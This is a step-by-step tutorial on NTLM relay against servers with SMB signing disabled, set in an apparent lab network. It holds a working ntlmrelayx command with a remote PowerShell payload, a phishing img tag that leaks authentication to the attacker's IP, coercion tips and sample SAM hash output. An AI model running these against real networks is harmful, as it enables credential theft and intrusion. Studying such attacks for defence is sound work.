## SMB Relay Attack Deep Dive## 🔒 1. Core Concept: SMB Signing
SMB signing acts as a cryptographic tamper-proof seal applied to every SMB packet. When enabled, the client and server sign each packet using a session key derived from the user's password hash.
## Key Security Guarantees

* Integrity: Verifies that the packet contents have not been modified while in transit.
* Authenticity: Confirms the packet originated from the specific user who authenticated the session.

⚠️ The Vulnerability: When SMB Signing is False, this seal is missing. The target server blindly accepts unsigned SMB packets, creating the security loophole necessary for a relay attack.

------------------------------
## 🔄 2. The NTLM Relay Attack Concept
This is a real-time, Man-in-the-Middle (MitM) attack. It does not crack password hashes offline. Instead, it forwards an active authentication session live to gain unauthorized access.

[ Victim Machine ] ------(Auth Request)------> [ Attacker (Kali) ] ------(Relayed Auth)------> [ Target Server ]


* The Goal: Trick a victim into authenticating to the attacker's machine.
* The Action: Instantly relay that authentication traffic to a target server that trusts the victim.

------------------------------
## 🛠️ 3. Step-by-Step Attack Scenario for WEB01## Environmental Setup

* Attacker IP (Kali Linux): 192.168.1.100
* Victim IP (Domain Admin PIRATE\DAve on PC01): 192.168.1.50
* Target Server IP (WEB01): 192.168.1.10

------------------------------
## Step 1: Attacker Listener Setup
Deploy an NTLM relay tool (such as Impacket's ntlmrelayx) on the Kali machine to listen for incoming authentication requests and prep the target destination.

# On Kali (192.168.1.100)
impacket-ntlmrelayx -t smb://192.168.1.10 -smb2support


* -t smb://192.168.1.10: Directs the relayed authentication toward the vulnerable target (WEB01).
* -smb2support: Ensures compatibility with modern SMB protocol versions.

------------------------------
## Step 2: The Luring & Trapping Phase
Force or trick the victim's machine into sending NTLM authentication to the Kali IP (192.168.1.100) using one of these primary vectors:

* LLMNR/NBT-NS Poisoning: Use tools like Responder to answer failed local name resolutions (e.g., a typo like \\filesharee). The victim is tricked into routing authentication to Kali.
* Malicious Links: Embed a hidden file path resource inside a phishing email or internal web page:

<img src="file://192.168.1.100/fake.jpg">

* Coerced Authentication: Exploit legacy services (like the Print Spooler via printerbug.py) to force a remote machine to authenticate back to the attacker.

------------------------------
## Step 3: The Relay in Action
When Domain Admin DAve (PC01) falls for the trap, the real-time proxy loop executes seamlessly:

[PC01: 192.168.1.50]                 [Kali: 192.168.1.100]               [WEB01: 192.168.1.10]

        |                                     |                                    |
        |--- 1. SMB Session Setup (NTLMv2) -->|                                    |
        |                                     |--- 2. Forward Auth Init ---------->|
        |                                     |<-- 3. Challenge Issued ------------|
        |<-- 4. Forward Challenge ------------|                                    |
        |--- 5. Encrypted Response ---------->|                                    |
        |                                     |--- 6. Forward Valid Response ----->|
        |                                     |<-- 7. Access Granted (Success) ----|


   1. Initiation: PC01 sends an NTLMv2 authentication attempt to Kali.
   2. Forwarding: ntlmrelayx intercepts the request and establishes a parallel connection to WEB01.
   3. The Challenge Loop: WEB01 generates a unique cryptographic challenge. ntlmrelayx passes it back to PC01. PC01 encrypts the challenge using DAve's hash and returns the response.
   4. Compromise: Kali passes the valid response back to WEB01. Because SMB signing is disabled, WEB01 cannot verify the physical origin of the packet. It grants complete network access to the attacker under PIRATE\DAve's privileges.

------------------------------
## Step 4: Exploitation on the Target
Once authenticated, ntlmrelayx automatically interacts with the target system to extract data or execute code.
## Extraction (SAM Hash Dumping)

[*] Authenticating against smb://192.168.1.10 as PIRATE\DAve SUCCEED
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::

## Execution (Remote Code Execution)

impacket-ntlmrelayx -t smb://192.168.1.10 -smb2support -c "powershell -enc <base64blob>"

------------------------------






